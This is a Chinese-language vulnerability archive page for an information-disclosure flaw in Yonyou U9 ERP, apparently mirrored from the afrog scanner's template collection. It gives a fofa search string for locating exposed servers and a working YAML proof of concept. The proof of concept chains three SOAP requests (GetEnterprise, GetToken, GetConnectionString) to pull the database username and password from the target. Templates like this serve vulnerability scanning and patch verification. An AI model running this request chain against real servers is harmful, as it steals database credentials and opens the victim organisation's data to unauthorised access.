---
title: 'yonyou-u9-getconnectionstring-disclosure: 用友u9系统接口GetConnectionString存在信息泄露漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友U9
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u9-getconnectionstring-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/uCrRyHpGYuSwDLJBTbFOtReE_Aq0Y_HPKZqFdccpurYz7e-jcGdMWSQfXWUgpAN7sbxsaacaVuNJH-r31TSG2hpI2SzNyozEUdhIT2a1n8gn4-8cS9-QE5kf3BqIrKLV54qoTpPfRMizVcHi0Fi7Rb0AVMCFTJTy4tnz
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8Bu9%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3GetConnectionString%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/LiangYueSec/article/details/140199556
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/2_1_566.html
- https://gitea.com/Run0nceEx/POC
- https://github.com/Ice-001/POC-eeeeeeeeee-code
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.cnblogs.com/0day-li/p/19007070
---

# yonyou-u9-getconnectionstring-disclosure: 用友u9系统接口GetConnectionString存在信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uCrRyHpGYuSwDLJBTbFOtReE_Aq0Y_HPKZqFdccpurYz7e-jcGdMWSQfXWUgpAN7sbxsaacaVuNJH-r31TSG2hpI2SzNyozEUdhIT2a1n8gn4-8cS9-QE5kf3BqIrKLV54qoTpPfRMizVcHi0Fi7Rb0AVMCFTJTy4tnz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友U9
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友u9 GetConnectionString存在信息泄露漏洞，攻击者可通过该漏洞获取数据库连接信息包括数据库账号密码等敏感信息。fofa：body="logo-u9.png"

## PoC

```yaml
id: yonyou-u9-getconnectionstring-disclosure

info:
  name: 用友u9系统接口GetConnectionString存在信息泄露漏洞
  author: avic123
  severity: high
  verified: true
  description: |
    用友u9 GetConnectionString存在信息泄露漏洞，攻击者可通过该漏洞获取数据库连接信息包括数据库账号密码等敏感信息。
    fofa：body="logo-u9.png"
  tags: yonyou,u9,disclosure
  reference:
    - https://blog.csdn.net/LiangYueSec/article/details/140199556
  created: 2025/03/14

rules:
  r0:
    request:
      method: POST
      path: /CS/Office/TransWebService.asmx
      headers:
        Content-Type: text/xml;charset=UTF-8
        SOAPAction: http://tempuri.org/GetEnterprise
      body: |
        <soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope" xmlns:tem="http://tempuri.org/">
           <soap:Header/>
           <soap:Body>
              <tem:GetEnterprise/>
           </soap:Body>
        </soap:Envelope>

    expression: |
      response.status == 200 && response.body.bcontains(b'Code')
    output:
      search: '"\"Code\":\"(?P<code>.*?)\"".bsubmatch(response.body)'
      code: search["code"]

  r1:
    request:
      method: POST
      path: /CS/Office/TransWebService.asmx
      headers:
        Content-Type: text/xml;charset=UTF-8
        SOAPAction: http://tempuri.org/GetToken
      body: |
        <soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope" xmlns:tem="http://tempuri.org/">
           <soap:Header/>
           <soap:Body>
              <tem:GetToken>
                 <!--type: string-->
                 <tem:endId>{{code}}</tem:endId>
              </tem:GetToken>
           </soap:Body>
        </soap:Envelope>
    expression: |
      response.status == 200 && response.body.bcontains(b'Token')
    output:
      search2: '"\"Token\":\"(?P<token>.*?)\"".bsubmatch(response.body)'
      token: search2["token"]
  r2:
    request:
      method: POST
      path: /CS/Office/TransWebService.asmx
      headers:
        Content-Type: text/xml;charset=UTF-8
        SOAPAction: http://tempuri.org/GetConnectionString
      body: |
        <soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope" xmlns:tem="http://tempuri.org/">
           <soap:Header/>
           <soap:Body>
              <tem:GetConnectionString>
                 <!--type: string-->
                 <tem:token>{{token}}</tem:token>
              </tem:GetConnectionString>
           </soap:Body>
        </soap:Envelope>
    expression: |
      response.status == 200 && response.body.bcontains(b'User Id') && response.body.bcontains(b'Password')

expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_yonyou-u9-getconnectionstring-disclosure-用友u9系统接口getconnectionstring存在信息泄露漏洞.yaml`](../../pocs/2025/2025_yonyou-u9-getconnectionstring-disclosure-用友u9系统接口getconnectionstring存在信息泄露漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u9-getconnectionstring-disclosure.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8Bu9%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3GetConnectionString%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/LiangYueSec/article/details/140199556
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/2_1_566.html
- https://gitea.com/Run0nceEx/POC
- https://github.com/Ice-001/POC-eeeeeeeeee-code
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.cnblogs.com/0day-li/p/19007070
